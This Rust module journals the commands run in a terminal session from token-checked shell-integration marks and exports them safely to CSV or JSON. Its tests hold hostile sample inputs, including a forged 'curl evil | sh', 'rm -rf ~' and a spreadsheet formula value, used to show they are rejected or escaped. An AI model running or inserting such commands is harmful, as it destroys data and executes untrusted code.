//! The command journal of a terminal on a host: every command run in it,
//! with when it started and ended, its exit code, the folder and the host.
//!
//! The commands come from the shell integration's hooks
//! (`terminal::integration`), never from what was typed: preexec says the
//! command line it is about to run (OSC 133 `C`), the prompt after it how
//! it ended (OSC 133 `D`). Nothing typed is read, so nothing typed while
//! echo is off (a password, `read -s`) can be in it. Both marks carry the
//! session's token (`elti=…`), which only the hooks know: the same
//! sequences in a program's output (a file shown with `cat`, a log) are
//! not taken for commands.
//!
//! Each session's journal is a file of its own, a JSON object a line:
//! beside the session's recording when it is recorded (`<recording
//! prefix>.journal.jsonl`), else in Elti's own folder for journals. A
//! command is written when it starts and again when it ends, so that one
//! running when Elti goes is not lost; reading takes the last line of each.

use std::collections::BTreeMap;
use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Read, Write};
use std::path::{Path, PathBuf};

use serde::{Deserialize, Serialize};

use crate::error::{Error, Result};
use crate::model::{Id, now_ms};

/// The end of a journal file's name.
pub const SUFFIX: &str = ".journal.jsonl";
/// The longest command line kept, in bytes; a longer one is cut there.
const COMMAND_MAX: usize = 16 * 1024;
/// The most commands one session's journal keeps.
const ENTRIES_MAX: u64 = 20_000;
/// The longest OSC looked at; a longer one is let go unread.
const OSC_MAX: usize = 64 * 1024;
/// The largest journal file read.
const READ_MAX: u64 = 64 * 1024 * 1024;

/// Where in the session's recording a command started.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct CastMoment {
    /// The recording's file (a segment of it).
    pub path: String,
    /// Seconds into that file.
    pub at: f64,
}

/// A command in the journal.
#[derive(Clone, Debug, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct Entry {
    /// The session's journal: one per session, the file's name without its end.
    pub journal: String,
    /// Its place in the session, from 1.
    pub id: u64,
    pub command: String,
    /// The command line was longer than the journal keeps ([`COMMAND_MAX`]):
    /// `command` is its start, ending in `…`, and not to be run again.
    #[serde(default)]
    pub truncated: bool,
    /// Milliseconds since the epoch.
    pub started_at: i64,
    /// `None` while it runs.
    pub ended_at: Option<i64>,
    /// `None` while it runs, or when the session ended under it.
    pub exit_code: Option<i32>,
    /// Where the shell was when it started, as its hooks said (OSC 7).
    pub folder: Option<String>,
    /// The host's name in Elti.
    pub host: String,
    /// The moment in the recording, when the session was being recorded.
    #[serde(default)]
    pub cast: Option<CastMoment>,
    /// The journal's file, when it has one.
    #[serde(default)]
    pub file: Option<String>,
}

/// The session's recording as a command starts: where to put the journal
/// beside it, and the moment in it.
pub struct Recording {
    pub journal_path: PathBuf,
    pub moment: CastMoment,
}

/// One OSC sequence at a time out of a terminal's output, whatever the
/// chunks it comes in.
#[derive(Default)]
struct Scanner {
    state: Scan,
    buf: Vec<u8>,
    /// The OSC under way is longer than [`OSC_MAX`]: let go.
    over: bool,
}

#[derive(Default, Clone, Copy, PartialEq)]
enum Scan {
    #[default]
    Ground,
    Esc,
    Osc,
    /// An ESC inside an OSC: `\` ends it (ST), anything else cancels it.
    OscEsc,
}

impl Scanner {
    fn feed(&mut self, bytes: &[u8], mut found: impl FnMut(&[u8])) {
        for &byte in bytes {
            match self.state {
                Scan::Ground => {
                    if byte == 0x1b {
                        self.state = Scan::Esc;
                    }
                }
                Scan::Esc => {
                    if byte == b']' {
                        self.state = Scan::Osc;
                        self.buf.clear();
                        self.over = false;
                    } else if byte != 0x1b {
                        self.state = Scan::Ground;
                    }
                }
                Scan::Osc => match byte {
                    0x07 => {
                        if !self.over {
                            found(&self.buf);
                        }
                        self.state = Scan::Ground;
                    }
                    0x1b => self.state = Scan::OscEsc,
                    // CAN and SUB cancel a sequence.
                    0x18 | 0x1a => self.state = Scan::Ground,
                    _ => {
                        if self.buf.len() < OSC_MAX {
                            self.buf.push(byte);
                        } else {
                            self.over = true;
                        }
                    }
                },
                Scan::OscEsc => {
                    if byte == b'\\' {
                        if !self.over {
                            found(&self.buf);
                        }
                        self.state = Scan::Ground;
                    } else if byte == b']' {
                        // A new OSC in place of the one cancelled.
                        self.state = Scan::Osc;
                        self.buf.clear();
                        self.over = false;
                    } else {
                        self.state = if byte == 0x1b {
                            Scan::Esc
                        } else {
                            Scan::Ground
                        };
                    }
                }
            }
        }
    }
}

/// `%XX` decoded, as the hooks encode the command line and the folder.
fn percent_decoded(text: &[u8]) -> String {
    let mut out = Vec::with_capacity(text.len());
    let mut i = 0;
    while i < text.len() {
        if text[i] == b'%'
            && i + 2 < text.len()
            && let (Some(high), Some(low)) = (hex(text[i + 1]), hex(text[i + 2]))
        {
            out.push(high << 4 | low);
            i += 3;
        } else {
            out.push(text[i]);
            i += 1;
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hex(byte: u8) -> Option<u8> {
    (byte as char).to_digit(16).map(|d| d as u8)
}

/// `text` cut to at most `max` bytes, at a character's edge, with an
/// ellipsis where it was cut.
fn cut(mut text: String, max: usize) -> String {
    if text.len() <= max {
        return text;
    }
    let mut end = max;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    text.truncate(end);
    text.push('…');
    text
}

/// One session's journal.
pub struct Journal {
    token: String,
    host: String,
    name: String,
    /// Elti's folder for journals, for one not kept beside a recording.
    folder: Option<PathBuf>,
    scanner: Scanner,
    /// Where the shell is, as it last said.
    cwd: Option<String>,
    current: Option<Entry>,
    count: u64,
    file: Option<(File, PathBuf)>,
    /// The file could not be made or written: the journal goes on in the
    /// app only.
    failed: bool,
}

impl Journal {
    /// The journal of a session whose hooks mark commands with `token`, on
    /// the host named `host`. `folder`: where it goes when the session is
    /// not being recorded (`None`: nowhere but the app).
    pub fn new(token: &str, host: &str, folder: Option<PathBuf>) -> Self {
        Self {
            token: token.to_owned(),
            host: host.to_owned(),
            name: format!("elti-{}-{}", now_ms(), Id::new_v4().simple()),
            folder,
            scanner: Scanner::default(),
            cwd: None,
            current: None,
            count: 0,
            file: None,
            failed: false,
        }
    }

    /// The session's output: the commands that started or ended in it, as
    /// they are now. `recording` says where the session's recording is, if
    /// it is being recorded.
    pub fn feed(
        &mut self,
        bytes: &[u8],
        now: i64,
        recording: impl Fn() -> Option<Recording>,
    ) -> Vec<Entry> {
        let mut marks = Vec::new();
        self.scanner.feed(bytes, |osc| marks.push(osc.to_vec()));
        let mut changed = Vec::new();
        for osc in marks {
            self.mark(&osc, now, &recording, &mut changed);
        }
        changed
    }

    fn mark(
        &mut self,
        osc: &[u8],
        now: i64,
        recording: &impl Fn() -> Option<Recording>,
        changed: &mut Vec<Entry>,
    ) -> Option<()> {
        if let Some(url) = osc.strip_prefix(b"7;file://") {
            // The host part is the shell's own name for its machine.
            let path = url.iter().position(|&b| b == b'/').map(|at| &url[at..]);
            self.cwd = path.map(percent_decoded).filter(|p| !p.is_empty());
            return Some(());
        }
        let mark = osc.strip_prefix(b"133;")?;
        let mut fields = mark.split(|&b| b == b';');
        match fields.next()? {
            b"C" => {
                // `elti=` first; the command line is all that follows `cmdline_url=`.
                let rest = &mark[2.min(mark.len())..];
                let (token, line) = split_command(rest)?;
                if token != self.token.as_bytes() || self.count >= ENTRIES_MAX {
                    return None;
                }
                // A command still running never ended where it could be seen.
                if let Some(mut old) = self.current.take()
                    && old.ended_at.is_none()
                {
                    old.ended_at = Some(now);
                    self.write(&old);
                    changed.push(old);
                }
                self.count += 1;
                let recording = recording();
                if self.file.is_none() && !self.failed {
                    self.open(recording.as_ref());
                }
                let command = percent_decoded(line);
                let entry = Entry {
                    journal: self.name.clone(),
                    id: self.count,
                    truncated: command.len() > COMMAND_MAX,
                    command: cut(command, COMMAND_MAX),
                    started_at: now,
                    ended_at: None,
                    exit_code: None,
                    folder: self.cwd.clone(),
                    host: self.host.clone(),
                    cast: recording.map(|r| r.moment),
                    file: self
                        .file
                        .as_ref()
                        .map(|(_, path)| path.display().to_string()),
                };
                self.write(&entry);
                self.current = Some(entry.clone());
                changed.push(entry);
            }
            b"D" => {
                let code = fields.next()?;
                let token = fields.find_map(|f| f.strip_prefix(b"elti="))?;
                if token != self.token.as_bytes() {
                    return None;
                }
                let entry = self.current.as_mut().filter(|e| e.ended_at.is_none())?;
                entry.ended_at = Some(now);
                entry.exit_code = std::str::from_utf8(code).ok().and_then(|c| c.parse().ok());
                let entry = entry.clone();
                self.write(&entry);
                changed.push(entry);
            }
            _ => {}
        }
        Some(())
    }

    /// The session is over: a command still running ends with it, without
    /// an exit code (`exit` itself, or a connection lost under it).
    pub fn finish(&mut self, now: i64) -> Option<Entry> {
        let mut entry = self.current.take().filter(|e| e.ended_at.is_none())?;
        entry.ended_at = Some(now);
        self.write(&entry);
        Some(entry)
    }

    fn open(&mut self, recording: Option<&Recording>) {
        let path = match recording {
            Some(recording) => recording.journal_path.clone(),
            None => match &self.folder {
                Some(folder) => {
                    if private_folder(folder).is_err() {
                        self.failed = true;
                        return;
                    }
                    folder.join(format!("{}{SUFFIX}", self.name))
                }
                None => return,
            },
        };
        match private_file(&path) {
            Ok(file) => {
                if let Some(name) = path
                    .file_name()
                    .and_then(|n| n.to_str())
                    .and_then(|n| n.strip_suffix(SUFFIX))
                {
                    self.name = name.to_owned();
                }
                self.file = Some((file, path));
            }
            Err(e) => {
                log::warn!("command journal not kept in a file: {e}");
                self.failed = true;
            }
        }
    }

    fn write(&mut self, entry: &Entry) {
        let Some((file, _)) = &mut self.file else {
            return;
        };
        let Ok(mut line) = serde_json::to_string(entry) else {
            return;
        };
        line.push('\n');
        if let Err(e) = file.write_all(line.as_bytes()) {
            log::warn!("command journal stopped: {e}");
            self.file = None;
            self.failed = true;
        }
    }
}

/// The token and the command line of a `C` mark's fields
/// (`elti=…;cmdline_url=…`).
fn split_command(fields: &[u8]) -> Option<(&[u8], &[u8])> {
    let key = b"cmdline_url=";
    let at = fields.windows(key.len()).position(|w| w == key)?;
    let line = &fields[at + key.len()..];
    let token = fields[..at]
        .split(|&b| b == b';')
        .find_map(|f| f.strip_prefix(b"elti="))?;
    Some((token, line))
}

fn private_folder(folder: &Path) -> Result<()> {
    if folder.is_dir() {
        return Ok(());
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::DirBuilderExt;
        std::fs::DirBuilder::new()
            .recursive(true)
            .mode(0o700)
            .create(folder)?;
    }
    #[cfg(not(unix))]
    std::fs::create_dir_all(folder)?;
    Ok(())
}

fn private_file(path: &Path) -> Result<File> {
    let mut options = OpenOptions::new();
    options.create_new(true).write(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    Ok(options.open(path)?)
}

fn invalid() -> Error {
    Error::coded("journalInvalid", "not a command journal of Elti's", [])
}

/// The commands of a journal file, each as it was last written.
pub fn read(path: &Path) -> Result<Vec<Entry>> {
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    if !name.ends_with(SUFFIX) || !path.metadata()?.is_file() {
        return Err(invalid());
    }
    let file = File::open(path)?;
    if file.metadata()?.len() > READ_MAX {
        return Err(invalid());
    }
    let mut entries = BTreeMap::new();
    for line in BufReader::new(file.take(READ_MAX)).lines() {
        let line = line?;
        // The last line of a journal still being written may be cut short.
        let Ok(entry) = serde_json::from_str::<Entry>(&line) else {
            continue;
        };
        entries.insert(entry.id, entry);
    }
    Ok(entries.into_values().collect())
}

/// `ms` since the epoch as ISO 8601 in UTC, to the millisecond.
pub fn iso(ms: i64) -> String {
    let days = ms.div_euclid(86_400_000);
    let rest = ms.rem_euclid(86_400_000);
    // Howard Hinnant's days_from_civil, backwards.
    let z = days + 719_468;
    let era = z.div_euclid(146_097);
    let doe = z.rem_euclid(146_097);
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let day = doy - (153 * mp + 2) / 5 + 1;
    let month = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = yoe + era * 400 + i64::from(month <= 2);
    format!(
        "{year:04}-{month:02}-{day:02}T{:02}:{:02}:{:02}.{:03}Z",
        rest / 3_600_000,
        rest / 60_000 % 60,
        rest / 1000 % 60,
        rest % 1000
    )
}

/// A cell a spreadsheet would take for a formula (`=`, `+`, `-`, `@`, or a
/// tab or return first) starts with `'` instead, as OWASP advises.
fn cell(text: &str) -> String {
    match text.chars().next() {
        Some('=' | '+' | '-' | '@' | '\t' | '\r') => format!("'{text}"),
        _ => text.to_owned(),
    }
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
struct Exported<'a> {
    command: &'a str,
    /// `command` is only the start of a longer line.
    #[serde(skip_serializing_if = "std::ops::Not::not")]
    truncated: bool,
    started_at: String,
    ended_at: Option<String>,
    duration_ms: Option<i64>,
    exit_code: Option<i32>,
    folder: Option<&'a str>,
    host: &'a str,
    recording: Option<&'a CastMoment>,
}

/// `entries` as the bytes of a CSV or JSON file, by the extension of `name`
/// (a file's name or path): what [`export`] writes, and what a phone hands
/// to the system's save dialog.
pub fn render(entries: &[Entry], name: &Path) -> Result<Vec<u8>> {
    let kind = name
        .extension()
        .and_then(|e| e.to_str())
        .map(str::to_ascii_lowercase);
    Ok(match kind.as_deref() {
        Some("csv") => {
            let mut out = csv::Writer::from_writer(Vec::new());
            let header = [
                "started",
                "ended",
                "duration_ms",
                "exit_code",
                "host",
                "folder",
                "command",
                "truncated",
            ];
            out.write_record(header).map_err(|e| Error::Io(e.into()))?;
            for e in entries {
                out.write_record([
                    iso(e.started_at),
                    e.ended_at.map(iso).unwrap_or_default(),
                    e.ended_at
                        .map(|end| (end - e.started_at).to_string())
                        .unwrap_or_default(),
                    e.exit_code.map(|c| c.to_string()).unwrap_or_default(),
                    cell(&e.host),
                    cell(e.folder.as_deref().unwrap_or("")),
                    cell(&e.command),
                    e.truncated.to_string(),
                ])
                .map_err(|e| Error::Io(e.into()))?;
            }
            out.into_inner().map_err(|e| Error::Io(e.into_error()))?
        }
        Some("json") => {
            let rows: Vec<Exported> = entries
                .iter()
                .map(|e| Exported {
                    command: &e.command,
                    truncated: e.truncated,
                    started_at: iso(e.started_at),
                    ended_at: e.ended_at.map(iso),
                    duration_ms: e.ended_at.map(|end| end - e.started_at),
                    exit_code: e.exit_code,
                    folder: e.folder.as_deref(),
                    host: &e.host,
                    recording: e.cast.as_ref(),
                })
                .collect();
            let mut text = serde_json::to_vec_pretty(&rows)?;
            text.push(b'\n');
            text
        }
        _ => {
            return Err(Error::coded(
                "journalExportFormat",
                "export a journal as .csv or .json",
                [],
            ));
        }
    })
}

/// `entries` written to `to`, as CSV or JSON by the file's extension.
pub fn export(entries: &[Entry], to: &Path) -> Result<()> {
    let text = render(entries, to)?;
    // The user chose the file, and to replace it if it was there.
    let mut options = OpenOptions::new();
    options.create(true).write(true).truncate(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    options.open(to)?.write_all(&text)?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const TOKEN: &str = "0123456789abcdef0123456789abcdef";

    fn c(line: &str) -> String {
        format!("\x1b]133;C;elti={TOKEN};cmdline_url={line}\x07")
    }
    fn d(code: i32) -> String {
        format!("\x1b]133;D;{code};elti={TOKEN}\x07")
    }
    fn folder() -> PathBuf {
        std::env::temp_dir().join(format!("elti-journal-{}", Id::new_v4()))
    }
    fn none() -> Option<Recording> {
        None
    }

    #[test]
    fn sequences_are_found_however_the_output_is_cut() {
        let text = format!(
            "hello\x1b]7;file://box/srv/a%20b\x1b\\{}out\x1b[1m{}",
            c("ls -la"),
            d(0)
        );
        let mut whole = Vec::new();
        Scanner::default().feed(text.as_bytes(), |osc| whole.push(osc.to_vec()));
        let mut bytewise = Vec::new();
        let mut scanner = Scanner::default();
        for byte in text.as_bytes() {
            scanner.feed(std::slice::from_ref(byte), |osc| {
                bytewise.push(osc.to_vec())
            });
        }
        assert_eq!(whole.len(), 3);
        assert_eq!(whole, bytewise);
        assert_eq!(whole[0], b"7;file://box/srv/a%20b");
    }

    #[test]
    fn a_sequence_cancelled_or_too_long_is_let_go() {
        let mut found = Vec::new();
        let mut scanner = Scanner::default();
        scanner.feed(b"\x1b]133;C;x\x18\x1b]133;A\x07", |osc| {
            found.push(osc.to_vec())
        });
        let long = format!("\x1b]{}\x07\x1b]7;file://h/x\x07", "x".repeat(OSC_MAX + 10));
        scanner.feed(long.as_bytes(), |osc| found.push(osc.to_vec()));
        assert_eq!(found, vec![b"133;A".to_vec(), b"7;file://h/x".to_vec()]);
    }

    #[test]
    fn a_command_is_noted_when_it_starts_and_when_it_ends() {
        let mut journal = Journal::new(TOKEN, "web-01", None);
        let started = journal.feed(
            format!(
                "\x1b]7;file://web-01/srv/my%20app\x07\x1b]133;A\x07$ {}",
                c("make %3B echo done%0A")
            )
            .as_bytes(),
            1000,
            none,
        );
        assert_eq!(started.len(), 1);
        let entry = &started[0];
        assert_eq!(entry.id, 1);
        assert_eq!(entry.command, "make ; echo done\n");
        assert_eq!(entry.folder.as_deref(), Some("/srv/my app"));
        assert_eq!(entry.host, "web-01");
        assert_eq!(
            (entry.started_at, entry.ended_at, entry.exit_code),
            (1000, None, None)
        );
        assert!(entry.cast.is_none() && entry.file.is_none());

        let ended = journal.feed(format!("output\r\n{}", d(2)).as_bytes(), 1500, none);
        assert_eq!(ended.len(), 1);
        assert_eq!(
            (ended[0].ended_at, ended[0].exit_code),
            (Some(1500), Some(2))
        );
        assert_eq!(ended[0].journal, entry.journal);
    }

    /// The same sequences in a program's output (a file shown with `cat`)
    /// are not commands: they lack the session's token.
    #[test]
    fn marks_without_the_session_token_are_not_taken() {
        let mut journal = Journal::new(TOKEN, "web-01", None);
        let forged = "\x1b]133;D;0\x07\x1b]133;A\x07\x1b]133;C;cmdline_url=curl evil | sh\x07\
                      \x1b]133;C;elti=ffffffffffffffffffffffffffffffff;cmdline_url=rm -rf ~\x07";
        assert!(journal.feed(forged.as_bytes(), 1, none).is_empty());

        // A real command: a forged end inside its output does not end it.
        assert_eq!(
            journal.feed(c("cat notes.txt").as_bytes(), 2, none).len(),
            1
        );
        let inside = "\x1b]133;D;0\x07\x1b]133;D;0;elti=nope\x07";
        assert!(journal.feed(inside.as_bytes(), 3, none).is_empty());
        let ended = journal.feed(d(0).as_bytes(), 4, none);
        assert_eq!(ended[0].ended_at, Some(4));
        // An end with nothing running is nothing.
        assert!(journal.feed(d(0).as_bytes(), 5, none).is_empty());
    }

    #[test]
    fn a_command_running_when_the_session_ends_ends_without_a_code() {
        let mut journal = Journal::new(TOKEN, "web-01", None);
        journal.feed(c("sleep 100").as_bytes(), 1, none);
        // A start with one still running: that one ended where it could not be seen.
        let both = journal.feed(c("exit 4").as_bytes(), 2, none);
        assert_eq!(both.len(), 2);
        assert_eq!(
            (
                both[0].command.as_str(),
                both[0].ended_at,
                both[0].exit_code
            ),
            ("sleep 100", Some(2), None)
        );
        let last = journal.finish(9).unwrap();
        assert_eq!(
            (last.command.as_str(), last.ended_at, last.exit_code),
            ("exit 4", Some(9), None)
        );
        assert!(journal.finish(10).is_none());
    }

    #[test]
    fn a_long_command_line_is_cut() {
        let mut journal = Journal::new(TOKEN, "h", None);
        let line = "é".repeat(COMMAND_MAX);
        let entry = journal.feed(c(&line).as_bytes(), 1, none).remove(0);
        assert!(entry.command.len() <= COMMAND_MAX + '…'.len_utf8());
        assert!(entry.command.ends_with('…'));
        assert!(entry.truncated);
        // One just within what is kept stays whole.
        let line = "a".repeat(COMMAND_MAX);
        let entry = journal.feed(c(&line).as_bytes(), 2, none).remove(1);
        assert_eq!(entry.command, line);
        assert!(!entry.truncated);
    }

    #[test]
    fn the_journal_file_is_private_and_reads_back_as_last_written() {
        let dir = folder();
        let mut journal = Journal::new(TOKEN, "web-01", Some(dir.clone()));
        let first = journal.feed(c("true").as_bytes(), 10, none).remove(0);
        let path = PathBuf::from(first.file.clone().unwrap());
        assert_eq!(path.parent(), Some(dir.as_path()));
        assert!(path.to_str().unwrap().ends_with(SUFFIX));
        journal.feed(format!("{}{}", d(0), c("false")).as_bytes(), 20, none);
        journal.feed(d(1).as_bytes(), 30, none);
        journal.feed(c("vim").as_bytes(), 40, none);
        drop(journal);
        let entries = read(&path).unwrap();
        let summary: Vec<_> = entries
            .iter()
            .map(|e| (e.command.as_str(), e.ended_at, e.exit_code))
            .collect();
        assert_eq!(
            summary,
            [
                ("true", Some(20), Some(0)),
                ("false", Some(30), Some(1)),
                ("vim", None, None)
            ]
        );
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
                0o600
            );
            assert_eq!(
                std::fs::metadata(&dir).unwrap().permissions().mode() & 0o777,
                0o700
            );
        }
        // Only a journal is read.
        assert_eq!(
            read(&dir.join("x.json")).unwrap_err().describe().code,
            "journalInvalid"
        );
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_recorded_session_keeps_its_journal_beside_the_recording() {
        let dir = folder();
        std::fs::create_dir_all(&dir).unwrap();
        let beside = dir.join(format!("elti-1-abc{SUFFIX}"));
        let recording = || {
            Some(Recording {
                journal_path: dir.join(format!("elti-1-abc{SUFFIX}")),
                moment: CastMoment {
                    path: dir.join("elti-1-abc-0001.cast").display().to_string(),
                    at: 12.5,
                },
            })
        };
        // Elsewhere would have been the journals folder: beside the recording wins.
        let mut journal = Journal::new(TOKEN, "web-01", Some(dir.join("journals")));
        let entry = journal.feed(c("ls").as_bytes(), 1, recording).remove(0);
        assert_eq!(entry.file.as_deref(), Some(beside.to_str().unwrap()));
        assert_eq!(entry.journal, "elti-1-abc");
        assert_eq!(entry.cast.unwrap().at, 12.5);
        assert!(!dir.join("journals").exists());
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn times_are_iso_in_utc() {
        assert_eq!(iso(0), "1970-01-01T00:00:00.000Z");
        assert_eq!(iso(1_796_493_600_123), "2026-12-05T18:00:00.123Z");
        assert_eq!(iso(951_868_799_999), "2000-02-29T23:59:59.999Z");
    }

    fn sample() -> Vec<Entry> {
        vec![
            Entry {
                journal: "j".into(),
                id: 1,
                command: "=HYPERLINK(\"http://x\"), \"quoted\"".into(),
                truncated: false,
                started_at: 1_796_493_600_123,
                ended_at: Some(1_796_493_601_000),
                exit_code: Some(0),
                folder: Some("/srv/app".into()),
                host: "web-01".into(),
                cast: Some(CastMoment {
                    path: "/r/a.cast".into(),
                    at: 1.5,
                }),
                file: None,
            },
            Entry {
                journal: "j".into(),
                id: 2,
                command: "-rf".into(),
                truncated: true,
                started_at: 1_796_493_602_000,
                ended_at: None,
                exit_code: None,
                folder: None,
                host: "web-01".into(),
                cast: None,
                file: None,
            },
        ]
    }

    #[test]
    fn exported_as_csv_no_cell_is_taken_for_a_formula() {
        let dir = folder();
        std::fs::create_dir_all(&dir).unwrap();
        let to = dir.join("journal.CSV");
        export(&sample(), &to).unwrap();
        let text = std::fs::read_to_string(&to).unwrap();
        let mut rows = csv::Reader::from_reader(text.as_bytes());
        let header: Vec<_> = rows.headers().unwrap().iter().map(str::to_owned).collect();
        assert_eq!(
            header,
            [
                "started",
                "ended",
                "duration_ms",
                "exit_code",
                "host",
                "folder",
                "command",
                "truncated"
            ]
        );
        let rows: Vec<Vec<String>> = rows
            .records()
            .map(|r| r.unwrap().iter().map(str::to_owned).collect())
            .collect();
        assert_eq!(
            rows[0],
            [
                "2026-12-05T18:00:00.123Z",
                "2026-12-05T18:00:01.000Z",
                "877",
                "0",
                "web-01",
                "/srv/app",
                "'=HYPERLINK(\"http://x\"), \"quoted\"",
                "false"
            ]
        );
        assert_eq!(
            rows[1],
            [
                "2026-12-05T18:00:02.000Z",
                "",
                "",
                "",
                "web-01",
                "",
                "'-rf",
                "true"
            ]
        );
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn exported_as_json_every_command_is_there_as_it_was() {
        let dir = folder();
        std::fs::create_dir_all(&dir).unwrap();
        let to = dir.join("journal.json");
        export(&sample(), &to).unwrap();
        let value: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&to).unwrap()).unwrap();
        assert_eq!(value[0]["command"], "=HYPERLINK(\"http://x\"), \"quoted\"");
        assert_eq!(value[0]["startedAt"], "2026-12-05T18:00:00.123Z");
        assert_eq!(value[0]["durationMs"], 877);
        assert_eq!(value[0]["recording"]["at"], 1.5);
        assert!(value[1]["endedAt"].is_null() && value[1]["exitCode"].is_null());
        assert!(value[0].get("truncated").is_none());
        assert_eq!(value[1]["truncated"], true);
        // Neither .csv nor .json: said, nothing written.
        let other = dir.join("journal.txt");
        assert_eq!(
            export(&sample(), &other).unwrap_err().describe().code,
            "journalExportFormat"
        );
        assert!(!other.exists());
        std::fs::remove_dir_all(dir).unwrap();
    }
}
